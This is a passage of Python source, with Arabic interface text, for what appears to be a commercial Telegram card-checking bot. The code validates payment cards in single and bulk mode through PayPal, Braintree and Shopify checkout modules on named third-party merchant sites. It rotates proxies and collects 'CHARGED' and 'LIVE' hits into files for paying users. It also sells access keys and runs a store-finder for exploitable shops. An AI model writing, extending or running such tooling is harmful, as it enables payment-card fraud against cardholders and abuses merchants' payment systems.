            return await update.message.reply_text("❌ صيغة البطاقة غير صالحة.")

        rows = DB.proxies_of(u["tg_id"])
        if not rows:
            return await no_proxy_msg(update)

        m = await update.message.reply_text(
            f"💰 <b>PayPal $1</b>\n"
            f"💳 <code>{html.escape(mask(card))}</code>\n"
            f"⏱ جاري الفحص...",
            parse_mode=ParseMode.HTML)

        async def progress_updater():
            secs = 0
            while True:
                await asyncio.sleep(10)
                secs += 10
                try:
                    await m.edit_text(
                        f"💰 <b>PayPal $1</b>\n"
                        f"💳 <code>{html.escape(mask(card))}</code>\n"
                        f"⏱ {secs}s...",
                        parse_mode=ParseMode.HTML)
                except Exception:
                    pass

        prog_task = asyncio.create_task(progress_updater())
        try:
            tries = min(PROXY_TRIES, len(rows))
            r = None
            for i in range(tries):
                px = PX.POOL.next(u["tg_id"], rows)
                if not px:
                    continue
                try:
                    r = await asyncio.wait_for(
                        PAYPAL.check(p["cc"], p["mm"], p["yy"], p["cvv"],
                                     proxy=px["url"], log=log.info),
                        timeout=SINGLE_TIMEOUT)
                except asyncio.TimeoutError:
                    r = {"status": "ERROR", "message": "مهلة",
                         "card": mask(card), "elapsed": SINGLE_TIMEOUT,
                         "proxy": px["url"], "site": "scienceforthechurch.org"}
                except Exception as e:
                    r = {"status": "ERROR", "message": f"{type(e).__name__}",
                         "card": mask(card), "elapsed": 0,
                         "proxy": px["url"], "site": "scienceforthechurch.org"}
                DB.report_proxy(px["id"], not is_proxy_error(r))
                if not is_proxy_error(r):
                    break
        finally:
            prog_task.cancel()
            try:
                await prog_task
            except asyncio.CancelledError:
                pass

        if is_proxy_error(r):
            return await proxy_dead_msg(update)

        DB.add_usage(u["tg_id"], 1)
        await m.edit_text(rtext(r) + "\n\n" + quota_line(DB.get_user(u['tg_id'])),
                          parse_mode=ParseMode.HTML,
                          reply_markup=kb_main(u["tg_id"]),
                          disable_web_page_preview=True)
        await push_hit(update.get_bot(), u["tg_id"], r)
    finally:
        BUSY.discard(u["tg_id"])


async def run_bulk_paypal(update, u, raw):
    lines = [l.strip() for l in raw.replace("\r", "").splitlines() if l.strip()]
    cards, seen, bad = [], set(), 0
    for l in lines:
        p = PPE.parse_card(l)
        if not p:
            bad += 1
            continue
        if p["cc"] in seen:
            continue
        seen.add(p["cc"])
        cards.append(p)
    if not cards:
        return await update.message.reply_text("❌ لا بطاقات صالحة.")

    rows = DB.proxies_of(u["tg_id"])
    if not rows:
        return await no_proxy_msg(update)

    allowed = await gate(update, u, len(cards))
    if not allowed:
        return
    note = ""
    if allowed < len(cards):
        note = f"\n⚠️ الكوتا تسمح بـ{allowed} فقط."
        cards = cards[:allowed]
    if len(cards) > MAX_CARDS:
        cards = cards[:MAX_CARDS]
        note += f"\n⚠️ الحد {MAX_CARDS}."

    tg = u["tg_id"]
    bot = update.get_bot()
    BUSY.add(tg)
    total = len(cards)

    msg = await update.message.reply_text(
        f"💰 <b>PayPal $1 — {total} بطاقة</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ بانتظار أول نتيجة...{note}",
        parse_mode=ParseMode.HTML)

    res, done, last, t0 = [], 0, 0.0, time.time()

    async def one(c):
        try:
            px = PX.POOL.next(tg, rows)
            if not px:
                return {"status": "ERROR", "message": "لا بروكسي", "card": mask(c["cc"]),
                        "elapsed": 0, "proxy": "-", "site": "scienceforthechurch.org"}
            r = await asyncio.wait_for(
                PAYPAL.check(c["cc"], c["mm"], c["yy"], c["cvv"],
                             proxy=px["url"], log=log.info),
                timeout=SINGLE_TIMEOUT)
            DB.report_proxy(px["id"], not is_proxy_error(r))
            return r
        except asyncio.TimeoutError:
            return {"status": "ERROR", "message": "مهلة", "card": mask(c["cc"]),
                    "elapsed": SINGLE_TIMEOUT, "proxy": "-",
                    "site": "scienceforthechurch.org"}
        except Exception as e:
            return {"status": "ERROR", "message": f"{type(e).__name__}",
                    "card": mask(c["cc"]), "elapsed": 0,
                    "proxy": "-", "site": "scienceforthechurch.org"}

    tasks = [asyncio.create_task(one(c)) for c in cards]
    try:
        for f in asyncio.as_completed(tasks):
            r = await f
            res.append(r)
            done += 1
            DB.add_usage(tg, 1)

            if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS"):
                await push_hit(bot, tg, r)

            now = time.time()
            if (now - last >= 4 and done < total) or done == total:
                last = now
                c = {}
                for x in res:
                    c[x["status"]] = c.get(x["status"], 0) + 1
                pct = int(done / total * 100) if total else 0
                elapsed = now - t0
                speed = done / elapsed if elapsed > 0 else 0
                eta = int((total - done) / speed) if speed > 0 else 0

                board = (
                    f"💰 <b>PayPal $1</b> — {done}/{total}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"{progress_bar(done, total)} {pct}%\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ CHARGED   · {c.get('CHARGED', 0)}\n"
                    f"⚡ APPROVED  · {c.get('APPROVED', 0) + c.get('LIVE', 0)}\n"
                    f"🔐 3DS       · {c.get('3DS', 0)}\n"
                    f"❌ DECLINED  · {c.get('DECLINED', 0)}\n"
                    f"🛠 ERROR     · {c.get('ERROR', 0)}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ {speed:.1f}/s · ⏱ متبقي ~{eta}s\n"
                    f"🕐 {int(elapsed)}s / {total} بطاقة"
                )
                try:
                    await msg.edit_text(board, parse_mode=ParseMode.HTML)
                except Exception:
                    pass

            if now - t0 > BULK_TIMEOUT:
                for t in tasks:
                    t.cancel()
                break
    finally:
        BUSY.discard(tg)

    hits = [r for r in res if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS")]
    c = {}
    err_reasons = {}
    for x in res:
        c[x["status"]] = c.get(x["status"], 0) + 1
        if x["status"] == "ERROR":
            reason = (x.get("message") or "?")[:40]
            err_reasons[reason] = err_reasons.get(reason, 0) + 1
    summary = f"<b>💰 PayPal — خلاصة</b> — {total}\n" + " · ".join(
        f"{ICONS.get(k, '❔')} {k}: <b>{v}</b>" for k, v in sorted(c.items()))
    if bad:
        summary += f"\nسطور خربانة: {bad}"
    if err_reasons:
        summary += "\n\n❌ <b>أسباب الفشل:</b>\n"
        for reason, cnt in sorted(err_reasons.items(), key=lambda x: -x[1])[:5]:
            summary += f"  • {html.escape(reason)}: <b>{cnt}</b>\n"
    await msg.edit_text(summary, parse_mode=ParseMode.HTML,
                        reply_markup=kb_main(tg))

    stamp = time.strftime("%Y%m%d-%H%M%S")
    if hits:
        body = "\n".join(
            f"{r['card']}|{r['status']}|{r.get('message') or '-'}"
            for r in hits
        )
        await update.message.reply_document(
            document=io.BytesIO(body.encode()),
            filename=f"paypal_hits_{stamp}.txt",
            caption=f"✅ {len(hits)} صابة PayPal — {CREDIT}")


# ---------------- PayPal Direct ----------------
async def run_single_paypal_direct(update, u, card):
    if not await gate(update, u, 1):
        return
    BUSY.add(u["tg_id"])
    try:
        p = PPD.parse_card(card)
        if not p:
            return await update.message.reply_text("❌ صيغة البطاقة غير صالحة.")

        rows = DB.proxies_of(u["tg_id"])
        if not rows:
            return await no_proxy_msg(update)

        m = await update.message.reply_text(
            f"💎 <b>PayPal Direct</b>\n"
            f"💳 <code>{html.escape(mask(card))}</code>\n"
            f"⏱ جاري الفحص...",
            parse_mode=ParseMode.HTML)

        async def progress_updater():
            secs = 0
            while True:
                await asyncio.sleep(10)
                secs += 10
                try:
                    await m.edit_text(
                        f"💎 <b>PayPal Direct</b>\n"
                        f"💳 <code>{html.escape(mask(card))}</code>\n"
                        f"⏱ {secs}s...",
                        parse_mode=ParseMode.HTML)
                except Exception:
                    pass

        prog_task = asyncio.create_task(progress_updater())
        try:
            tries = min(PROXY_TRIES, len(rows))
            r = None
            for i in range(tries):
                px = PX.POOL.next(u["tg_id"], rows)
                if not px:
                    continue
                try:
                    r = await asyncio.wait_for(
                        PAYPAL_DIRECT.check(p["cc"], p["mm"], p["yy"], p["cvv"],
                                            proxy=px["url"], log=log.info),
                        timeout=SINGLE_TIMEOUT)
                except asyncio.TimeoutError:
                    r = {"status": "ERROR", "message": "مهلة",
                         "card": mask(card), "elapsed": SINGLE_TIMEOUT,
                         "proxy": px["url"], "site": "switchupcb.com"}
                except Exception as e:
                    r = {"status": "ERROR", "message": f"{type(e).__name__}",
                         "card": mask(card), "elapsed": 0,
                         "proxy": px["url"], "site": "switchupcb.com"}
                DB.report_proxy(px["id"], not is_proxy_error(r))
                if not is_proxy_error(r):
                    break
        finally:
            prog_task.cancel()
            try:
                await prog_task
            except asyncio.CancelledError:
                pass

        if is_proxy_error(r):
            return await proxy_dead_msg(update)

        DB.add_usage(u["tg_id"], 1)
        await m.edit_text(rtext(r) + "\n\n" + quota_line(DB.get_user(u['tg_id'])),
                          parse_mode=ParseMode.HTML,
                          reply_markup=kb_main(u["tg_id"]),
                          disable_web_page_preview=True)
        await push_hit(update.get_bot(), u["tg_id"], r)
    finally:
        BUSY.discard(u["tg_id"])


async def run_bulk_paypal_direct(update, u, raw):
    lines = [l.strip() for l in raw.replace("\r", "").splitlines() if l.strip()]
    cards, seen, bad = [], set(), 0
    for l in lines:
        p = PPD.parse_card(l)
        if not p:
            bad += 1
            continue
        if p["cc"] in seen:
            continue
        seen.add(p["cc"])
        cards.append(p)
    if not cards:
        return await update.message.reply_text("❌ لا بطاقات صالحة.")

    rows = DB.proxies_of(u["tg_id"])
    if not rows:
        return await no_proxy_msg(update)

    allowed = await gate(update, u, len(cards))
    if not allowed:
        return
    note = ""
    if allowed < len(cards):
        note = f"\n⚠️ الكوتا تسمح بـ{allowed} فقط."
        cards = cards[:allowed]
    if len(cards) > MAX_CARDS:
        cards = cards[:MAX_CARDS]
        note += f"\n⚠️ الحد {MAX_CARDS}."

    tg = u["tg_id"]
    bot = update.get_bot()
    BUSY.add(tg)
    total = len(cards)

    msg = await update.message.reply_text(
        f"💎 <b>PayPal Direct — {total} بطاقة</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ بانتظار أول نتيجة...{note}",
        parse_mode=ParseMode.HTML)

    res, done, last, t0 = [], 0, 0.0, time.time()

    async def one(c):
        try:
            px = PX.POOL.next(tg, rows)
            if not px:
                return {"status": "ERROR", "message": "لا بروكسي", "card": mask(c["cc"]),
                        "elapsed": 0, "proxy": "-", "site": "switchupcb.com"}
            r = await asyncio.wait_for(
                PAYPAL_DIRECT.check(c["cc"], c["mm"], c["yy"], c["cvv"],
                                    proxy=px["url"], log=log.info),
                timeout=SINGLE_TIMEOUT)
            DB.report_proxy(px["id"], not is_proxy_error(r))
            return r
        except asyncio.TimeoutError:
            return {"status": "ERROR", "message": "مهلة", "card": mask(c["cc"]),
                    "elapsed": SINGLE_TIMEOUT, "proxy": "-",
                    "site": "switchupcb.com"}
        except Exception as e:
            return {"status": "ERROR", "message": f"{type(e).__name__}",
                    "card": mask(c["cc"]), "elapsed": 0,
                    "proxy": "-", "site": "switchupcb.com"}

    tasks = [asyncio.create_task(one(c)) for c in cards]
    try:
        for f in asyncio.as_completed(tasks):
            r = await f
            res.append(r)
            done += 1
            DB.add_usage(tg, 1)

            if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS"):
                await push_hit(bot, tg, r)

            now = time.time()
            if (now - last >= 4 and done < total) or done == total:
                last = now
                c = {}
                for x in res:
                    c[x["status"]] = c.get(x["status"], 0) + 1
                pct = int(done / total * 100) if total else 0
                elapsed = now - t0
                speed = done / elapsed if elapsed > 0 else 0
                eta = int((total - done) / speed) if speed > 0 else 0

                board = (
                    f"💎 <b>PayPal Direct</b> — {done}/{total}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"{progress_bar(done, total)} {pct}%\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ CHARGED   · {c.get('CHARGED', 0)}\n"
                    f"⚡ APPROVED  · {c.get('APPROVED', 0) + c.get('LIVE', 0)}\n"
                    f"🔐 3DS       · {c.get('3DS', 0)}\n"
                    f"❌ DECLINED  · {c.get('DECLINED', 0)}\n"
                    f"🛠 ERROR     · {c.get('ERROR', 0)}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ {speed:.1f}/s · ⏱ متبقي ~{eta}s\n"
                    f"🕐 {int(elapsed)}s / {total} بطاقة"
                )
                try:
                    await msg.edit_text(board, parse_mode=ParseMode.HTML)
                except Exception:
                    pass

            if now - t0 > BULK_TIMEOUT:
                for t in tasks:
                    t.cancel()
                break
    finally:
        BUSY.discard(tg)

    hits = [r for r in res if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS")]
    c = {}
    err_reasons = {}
    for x in res:
        c[x["status"]] = c.get(x["status"], 0) + 1
        if x["status"] == "ERROR":
            reason = (x.get("message") or "?")[:40]
            err_reasons[reason] = err_reasons.get(reason, 0) + 1
    summary = f"<b>💎 PayPal Direct — خلاصة</b> — {total}\n" + " · ".join(
        f"{ICONS.get(k, '❔')} {k}: <b>{v}</b>" for k, v in sorted(c.items()))
    if bad:
        summary += f"\nسطور خربانة: {bad}"
    if err_reasons:
        summary += "\n\n❌ <b>أسباب الفشل:</b>\n"
        for reason, cnt in sorted(err_reasons.items(), key=lambda x: -x[1])[:5]:
            summary += f"  • {html.escape(reason)}: <b>{cnt}</b>\n"
    await msg.edit_text(summary, parse_mode=ParseMode.HTML,
                        reply_markup=kb_main(tg))

    stamp = time.strftime("%Y%m%d-%H%M%S")
    if hits:
        body = "\n".join(
            f"{r['card']}|{r['status']}|{r.get('message') or '-'}"
            for r in hits
        )
        await update.message.reply_document(
            document=io.BytesIO(body.encode()),
            filename=f"paypal_direct_hits_{stamp}.txt",
            caption=f"✅ {len(hits)} صابة PayPal Direct — {CREDIT}")


# ---------------- commands ----------------
async def chk_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    a = ctx.args
    if len(a) >= 2:
        return await run_single_shopify(update, u, a[0], a[1], "charge")
    return await update.message.reply_text(
        "📖 <b>الاستخدام:</b>\n<code>/chk site.com 4242...</code>",
        parse_mode=ParseMode.HTML,
        reply_markup=kb_main(u["tg_id"]))


async def mchk_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    a = ctx.args
    if a:
        STATE[u["tg_id"]] = {"step": "shopify_file", "site": a[0]}
        return await update.message.reply_text(
            f"📄 أرسل ملف .txt\n🌐 {html.escape(a[0])}",
            parse_mode=ParseMode.HTML, reply_markup=kb_cancel())
    STATE[u["tg_id"]] = {"step": "shopify_site"}
    return await update.message.reply_text("🔗 أرسل رابط المتجر:",
                                           reply_markup=kb_cancel())


async def st_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    a = ctx.args
    if len(a) >= 1:
        return await run_single_braintree(update, u, a[0])
    STATE[u["tg_id"]] = {"step": "braintree_card"}
    return await update.message.reply_text(
        "💳 أرسل البطاقة\nمثال: <code>5143...|04|30|340</code>",
        parse_mode=ParseMode.HTML, reply_markup=kb_cancel())


async def mst_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    STATE[u["tg_id"]] = {"step": "braintree_file"}
    return await update.message.reply_text("📄 أرسل ملف .txt", reply_markup=kb_cancel())


async def pp_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    a = ctx.args
    if len(a) >= 1:
        return await run_single_paypal(update, u, a[0])
    STATE[u["tg_id"]] = {"step": "paypal_card"}
    return await update.message.reply_text(
        "💰 أرسل البطاقة\nمثال: <code>5143...|04|30|340</code>",
        parse_mode=ParseMode.HTML, reply_markup=kb_cancel())


async def mpp_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    STATE[u["tg_id"]] = {"step": "paypal_file"}
    return await update.message.reply_text("📄 أرسل ملف .txt", reply_markup=kb_cancel())


async def ppd_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    a = ctx.args
    if len(a) >= 1:
        return await run_single_paypal_direct(update, u, a[0])
    STATE[u["tg_id"]] = {"step": "paypal_direct_card"}
    return await update.message.reply_text(
        "💎 أرسل البطاقة\nمثال: <code>5143...|04|30|340</code>",
        parse_mode=ParseMode.HTML, reply_markup=kb_cancel())


async def mppd_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    STATE[u["tg_id"]] = {"step": "paypal_direct_file"}
    return await update.message.reply_text("📄 أرسل ملف .txt", reply_markup=kb_cancel())


# ---------------- dot commands ----------------
async def dot_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = (update.message.text or "").strip()
    if not text.startswith("."):
        return
    parts = text[1:].split(None, 1)
    cmd = parts[0].lower()
    rest = parts[1] if len(parts) > 1 else ""
    ctx.args = rest.split() if rest else []

    if cmd == "chk":
        return await chk_cmd(update, ctx)
    if cmd == "mchk":
        return await mchk_cmd(update, ctx)
    if cmd == "st":
        return await st_cmd(update, ctx)
    if cmd == "mst":
        return await mst_cmd(update, ctx)
    if cmd == "pp":
        return await pp_cmd(update, ctx)
    if cmd == "mpp":
        return await mpp_cmd(update, ctx)
    if cmd == "ppd":
        return await ppd_cmd(update, ctx)
    if cmd == "mppd":
        return await mppd_cmd(update, ctx)


# ---------------- router ----------------
async def on_button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    d = q.data

    if d.startswith("adm_"):
        return await ADM.handle_admin_callback(update, ctx)

    await q.answer()
    u = DB.sync_user(q.from_user)
    tg = q.from_user.id

    if d == "home":
        STATE.pop(tg, None)
        return await q.edit_message_text(WELCOME + "\n\n" + quota_line(u),
                                         parse_mode=ParseMode.HTML,
                                         reply_markup=kb_main(tg))
    if d == "cancel":
        STATE.pop(tg, None)
        return await q.edit_message_text("تم الإلغاء.", reply_markup=kb_main(tg))
    if d == "me":
        eff = DB.effective(u)
        exp = time.strftime("%Y-%m-%d", time.localtime(eff["expires_at"])) if eff["expires_at"] else "—"
        count = DB.count_proxies(u["tg_id"])
        txt = (
            f"👤 <b>حسابي</b>\n\n"
            f"🆔 ID: <code>{u['tg_id']}</code>\n"
            f"💎 <b>الخطة:</b> {eff['plan']}\n"
            f"🔑 <b>المفتاح:</b> <code>{html.escape(str(eff['key'] or '—'))}</code>\n"
            f"📅 <b>ينتهي:</b> {exp}\n"
            f"📱 <b>الأجهزة:</b> {eff['max_devices']}\n"
            f"🌐 <b>البروكسيات المتاحة:</b> {count}\n\n"
            f"{quota_line(u)}"
        )
        return await q.edit_message_text(txt, parse_mode=ParseMode.HTML,
                                         reply_markup=kb_back())
    if d == "prices":
        return await q.edit_message_text(
            await prices_text(), parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📞 تواصل مع الأدمن", url=ADMIN_CONTACT)],
                [InlineKeyboardButton("🔙 رجوع", callback_data="home")],
            ]))
    if d == "buy_proxy":
        return await q.edit_message_text(
            await buy_proxy_text(), parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📞 تواصل مع الأدمن", url=ADMIN_CONTACT)],
                [InlineKeyboardButton("🔙 رجوع", callback_data="home")],
            ]))
    if d == "help":
        return await q.edit_message_text(
            await help_text(), parse_mode=ParseMode.HTML, reply_markup=kb_back())
    if d == "redeem":
        STATE[tg] = {"step": "redeem"}
        return await q.edit_message_text("🔑 أرسل المفتاح:", reply_markup=kb_cancel())


async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    tg = u["tg_id"]
    t = (update.message.text or "").strip()
    st = STATE.get(tg)

    if tg in BUSY:
        return await update.message.reply_text("⏳ عندك فحص شغّال.")

    if st and st["step"] == "redeem":
        STATE.pop(tg, None)
        ok, msg = DB.redeem(tg, t)
        return await update.message.reply_text(msg, parse_mode=ParseMode.HTML,
                                               reply_markup=kb_main(tg))

    if st and st["step"] == "braintree_card":
        STATE.pop(tg, None)
        return await run_single_braintree(update, u, t.splitlines()[0])

    if st and st["step"] == "paypal_card":
        STATE.pop(tg, None)
        return await run_single_paypal(update, u, t.splitlines()[0])

    if st and st["step"] == "paypal_direct_card":
        STATE.pop(tg, None)
        return await run_single_paypal_direct(update, u, t.splitlines()[0])

    if st and st["step"] == "shopify_site":
        if " " in t or "." not in t:
            return await update.message.reply_text("رابط غير صحيح.")
        st["site"] = t
        st["step"] = "shopify_file"
        return await update.message.reply_text(
            f"📄 أرسل ملف .txt\n🌐 {html.escape(t)}",
            parse_mode=ParseMode.HTML, reply_markup=kb_cancel())

    if not st:
        return await update.message.reply_text(
            "📖 استخدم الأوامر:\n"
            "• <code>/chk site.com card</code> — Shopify\n"
            "• <code>/st card</code> — Braintree\n"
            "• <code>/pp card</code> — PayPal\n"
            "• <code>/ppd card</code> — PayPal Direct\n"
            "• <code>/me</code> — حسابي",
            parse_mode=ParseMode.HTML, reply_markup=kb_main(tg))


async def on_doc(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    tg = u["tg_id"]
    doc = update.message.document
    st = STATE.get(tg)
    if tg in BUSY:
        return await update.message.reply_text("⏳ مشغول.")
    valid_steps = ("shopify_file", "braintree_file", "paypal_file", "paypal_direct_file")
    if not st or st["step"] not in valid_steps:
        return await update.message.reply_text("ابدأ من /mchk أو /mst أو /mpp أو /mppd.")
    if not (doc.file_name or "").lower().endswith((".txt", ".csv")):
        return await update.message.reply_text("❌ ملف .txt فقط")
    if doc.file_size and doc.file_size > 5 * 1024 * 1024:
        return await update.message.reply_text("❌ أكبر من 5MB")

    raw = (await (await doc.get_file()).download_as_bytearray()).decode("utf-8", "ignore")
    site = st.get("site")
    step = st["step"]
    STATE.pop(tg, None)

    if step == "braintree_file":
        return await run_bulk_braintree(update, u, raw)
    if step == "paypal_file":
        return await run_bulk_paypal(update, u, raw)
    if step == "paypal_direct_file":
        return await run_bulk_paypal_direct(update, u, raw)
    if step == "shopify_file":
        return await run_bulk_shopify(update, u, site, raw, "charge")


# ---------------- admin commands ----------------
async def admin(update: Update, _):
    if not is_admin(update.effective_user.id):
        return
    await update.message.reply_text(
        ADM.txt_admin_main(), parse_mode=ParseMode.HTML,
        reply_markup=ADM.kb_admin_main())


async def genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    a = ctx.args
    if not a or a[0] not in DB.DURATIONS:
        return await update.message.reply_text(
            "مثال: <code>/genkey 30d 5</code>\nالمدد: <code>"
            + " ".join(DB.DURATIONS) + "</code>", parse_mode=ParseMode.HTML)
    count = min(int(a[1]), 50) if len(a) > 1 and a[1].isdigit() else 1
    dev = int(a[2]) if len(a) > 2 and a[2].isdigit() else None
    codes = DB.new_keys(a[0], count, update.effective_user.id, dev)
    if not codes:
        return await update.message.reply_text("❌ فشل إنشاء المفاتيح.")
    await update.message.reply_text(
        f"✅ <b>{len(codes)}</b> مفتاح · {a[0]}\n\n"
        + "\n".join(f"<code>{c}</code>" for c in codes),
        parse_mode=ParseMode.HTML)


async def keys_cmd(update: Update, _):
    if not is_admin(update.effective_user.id):
        return
    rows = DB.list_keys()
    if not rows:
        return await update.message.reply_text("لا مفاتيح.")
    out = []
    for r in rows:
        st = "🚫" if r["revoked"] else ("⌛️" if (r["expires_at"] or 0) < time.time() else "✅")
        out.append(f"{st} <code>{r['code']}</code> "
                   f"{len(DB.devices_of(r['code']))}/{r['max_devices']}")
    await update.message.reply_text("\n".join(out), parse_mode=ParseMode.HTML)


async def revoke(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args:
        return
    ok = DB.revoke_key("".join(ctx.args))
    await update.message.reply_text("🚫 تم الإلغاء." if ok else "❌ المفتاح غير موجود.")


async def resetdev(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args:
        return
    ok = DB.reset_devices("".join(ctx.args))
    await update.message.reply_text("♻️ تم تصفير الأجهزة." if ok else "❌ المفتاح غير موجود.")


async def broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    txt = update.message.text.partition(" ")[2]
    if not txt:
        return await update.message.reply_text("أرسل النص.")
    ok = 0
    for r in DB.all_users():
        try:
            await ctx.bot.send_message(r["tg_id"], txt)
            ok += 1
            await asyncio.sleep(0.05)
        except Exception:
            pass
    await update.message.reply_text(f"📢 {ok} وصل.")


async def broadcast_pro(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    txt = update.message.text.partition(" ")[2]
    if not txt:
        return await update.message.reply_text("أرسل النص.")
    ok = 0
    for r in DB.all_users():
        try:
            u = DB.get_user(r["tg_id"])
            if u and DB.effective(u)["plan"] == "pro":
                await ctx.bot.send_message(r["tg_id"], txt)
                ok += 1
                await asyncio.sleep(0.05)
        except Exception:
            pass
    await update.message.reply_text(f"💎 {ok} وصل.")


async def broadcast_free(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    txt = update.message.text.partition(" ")[2]
    if not txt:
        return await update.message.reply_text("أرسل النص.")
    ok = 0
    for r in DB.all_users():
        try:
            u = DB.get_user(r["tg_id"])
            if u and DB.effective(u)["plan"] == "free":
                await ctx.bot.send_message(r["tg_id"], txt)
                ok += 1
                await asyncio.sleep(0.05)
        except Exception:
            pass
    await update.message.reply_text(f"🎁 {ok} وصل.")


# ---------------- store_finder ----------------
async def _store_finder_task(application):
    async def send_to_admins(text):
        for admin_id in ADMINS:
            try:
                await application.bot.send_message(
                    admin_id, text, parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True)
            except Exception as e:
                log.warning("store_finder: فشل إرسال للأدمن %s: %s", admin_id, e)

    try:
        finder = SF.StoreFinder(send_callback=send_to_admins)
        log.info("store_finder: بدء الخدمة")
        await finder.run()
    except asyncio.CancelledError:
        log.info("store_finder: تم الإيقاف")
        raise
    except Exception as e:
        log.exception("store_finder: خطأ: %s", e)


async def start_finder_from_panel(application):
    global STORE_FINDER_TASK
    if STORE_FINDER_TASK and not STORE_FINDER_TASK.done():
        return False
    STORE_FINDER_TASK = asyncio.create_task(_store_finder_task(application))
    return True


def stop_finder_from_panel():
    global STORE_FINDER_TASK
    if STORE_FINDER_TASK and not STORE_FINDER_TASK.done():
        STORE_FINDER_TASK.cancel()
        STORE_FINDER_TASK = None
        return True
    return False


async def stores_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global STORE_FINDER_TASK
    if not is_admin(update.effective_user.id):
        return
    if STORE_FINDER_TASK and not STORE_FINDER_TASK.done():
        return await update.message.reply_text("⚠️ store_finder يعمل بالفعل.")
    STORE_FINDER_TASK = asyncio.create_task(_store_finder_task(ctx.application))
    await update.message.reply_text(
        "✅ بدأ باحث المتاجر.\nسترسل المتاجر الصالحة لك هنا تلقائياً.\n"
        "للإيقاف: /stores_stop")


async def stores_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global STORE_FINDER_TASK
    if not is_admin(update.effective_user.id):
        return
    if STORE_FINDER_TASK and not STORE_FINDER_TASK.done():
        STORE_FINDER_TASK.cancel()
        STORE_FINDER_TASK = None
        return await update.message.reply_text("🛑 تم إيقاف باحث المتاجر.")
    await update.message.reply_text("ℹ️ store_finder لا يعمل.")


async def stores_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if STORE_FINDER_TASK and not STORE_FINDER_TASK.done():
        await update.message.reply_text("🟢 store_finder يعمل الآن.")
    else:
        await update.message.reply_text("🔴 store_finder متوقف.\nللبدء: /stores_start")


async def on_err(update, ctx):
    log.exception("err", exc_info=ctx.error)


# ---------------- startup ----------------
async def _post_init(application):
    try:
        application.create_task(SCRAPER.loop())
        log.info("scraper: بدأت الخدمة الخلفية")
    except Exception as e:
        log.exception("post_init error: %s", e)


def main():
    try:
        DB.init()
        log.info("db ready · admins=%s", ADMINS)
        a = (Application.builder()
             .token(TOKEN)
             .post_init(_post_init)
             .build())
        for name, fn in [
            ("start", start), ("chk", chk_cmd), ("mchk", mchk_cmd),
            ("st", st_cmd), ("mst", mst_cmd),
            ("pp", pp_cmd), ("mpp", mpp_cmd),
            ("ppd", ppd_cmd), ("mppd", mppd_cmd),
            ("redeem", redeem_cmd), ("me", me_cmd), ("proxy", proxy_cmd),
            ("channel", channel), ("ping", ping), ("cancel", cancel),
            ("admin", admin), ("panel", admin),
            ("genkey", genkey), ("keys", keys_cmd),
            ("revoke", revoke), ("resetdev", resetdev), ("broadcast", broadcast),
            ("broadcast_pro", broadcast_pro), ("broadcast_free", broadcast_free),
            ("stores_start", stores_start), ("stores_stop", stores_stop),
            ("stores_status", stores_status),
        ]:
            a.add_handler(CommandHandler(name, fn))
        a.add_handler(CallbackQueryHandler(on_button))
        a.add_handler(MessageHandler(filters.Document.ALL, on_doc))
        a.add_handler(MessageHandler(filters.Regex(r"^\."), dot_handler))
        a.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
        a.add_error_handler(on_err)
        log.info("starting bot polling...")
        a.run_polling(drop_pending_updates=True, allowed_updates=Update.ALL_TYPES)
    except Exception as e:
        log.exception("main error: %s", e)
        raise


if __name__ == "__main__":
    main()
